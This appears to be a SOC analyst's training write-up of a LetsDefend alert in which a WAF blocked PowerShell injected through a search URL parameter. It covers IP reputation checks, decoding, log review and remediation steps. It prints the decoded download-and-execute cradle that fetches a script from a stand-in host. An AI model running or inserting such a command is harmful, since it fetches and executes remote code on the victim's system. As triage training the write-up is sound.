# Alert #3 — SOC175 - PowerShell Found in Requested URL

## 📋 Alert Details

| Field | Value |
|-------|-------|
| **Alert Name** | SOC175 - PowerShell Found in Requested URL |
| **Alert Type** | Web Attack |
| **Severity** | High |
| **Date** | 2024-01-20 |
| **Source IP** | 45.33.32.156 |
| **Destination IP** | 10.10.10.15 (Web Server) |
| **Requested URL** | `/search?q=powershell%20-enc%20base64string` |
| **Affected Host** | WEB-SERVER-01 |
| **Verdict** | ✅ True Positive |

---

## 📖 What Happened

The web application firewall (WAF) detected a suspicious HTTP request containing PowerShell commands encoded in Base64 within the URL query parameter. This is a classic web attack technique where attackers try to inject and execute PowerShell commands through a vulnerable web application.

---

## 🔍 Investigation Steps

### Step 1 — Initial Triage
- WAF alert triggered for suspicious URL pattern
- PowerShell commands in a URL is never normal
- Severity: High — could indicate Remote Code Execution (RCE) attempt

### Step 2 — Investigate Source IP
- Source IP: `45.33.32.156`
- Checked on **VirusTotal** → Flagged by 5 vendors as malicious
- Checked on **AbuseIPDB** → 312 abuse reports, known scanner/attacker IP
- IP belongs to a VPS hosting provider (attackers often use VPS)
- Country: United States (but likely a rented server)

### Step 3 — Decode the PowerShell Command
- Used **CyberChef** to decode the Base64 encoded string
- Encoded string: `powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...`
- Decoded command:
```powershell
IEX (New-Object Net.WebClient).DownloadString('http://malicious-site.com/payload.ps1')
```
- This command downloads and executes a malicious PowerShell script from a remote server
- This is a **fileless malware** technique

### Step 4 — Check Web Server Logs
- Reviewed web server logs in **Log Management**
- Found the request was made at 09:14:32 UTC
- HTTP Response Code: **403 Forbidden** (WAF blocked the request ✅)
- No successful execution occurred
- Found 47 similar requests from the same IP in the past hour (scanning behavior)

### Step 5 — Check for Successful Execution
- Reviewed endpoint logs on `WEB-SERVER-01`
- No PowerShell processes spawned from web server process
- No outbound connections to `malicious-site.com`
- Attack was blocked successfully

---

## 🧠 Analysis

This is a **web-based PowerShell injection attack**:
- Attacker tried to exploit a search parameter to inject PowerShell
- The encoded command attempts to download a remote payload (fileless malware)
- WAF blocked the request — attack did NOT succeed
- The attacker sent 47+ requests — automated scanning tool

Attack Technique: **MITRE ATT&CK T1059.001** — Command and Scripting Interpreter: PowerShell

---

## ✅ Verdict: TRUE POSITIVE

---

## 🛠️ Remediation Steps

1. Block IP `45.33.32.156` permanently at firewall
2. Review WAF rules to ensure similar attacks are blocked
3. Check if the web application properly sanitizes input parameters
4. Scan web server for any signs of compromise
5. Add the malicious domain `malicious-site.com` to DNS blocklist
6. Update WAF signatures if needed

---

## 📸 Evidence

- Screenshot 1: WAF alert in LetsDefend → `screenshots/alert-03/waf-alert.png`
- Screenshot 2: AbuseIPDB source IP → `screenshots/alert-03/abuseipdb-ip.png`
- Screenshot 3: CyberChef decoded command → `screenshots/alert-03/cyberchef-decode.png`
- Screenshot 4: Web server logs → `screenshots/alert-03/webserver-logs.png`

---

## 💡 Lessons Learned

- Always decode Base64 strings in URLs — they often hide malicious commands
- PowerShell in a URL query parameter is always suspicious
- WAF blocking saved the server — WAF rules are critical
- Multiple requests from same IP = automated attack tool (scanner)
- Check MITRE ATT&CK framework to understand attack techniques
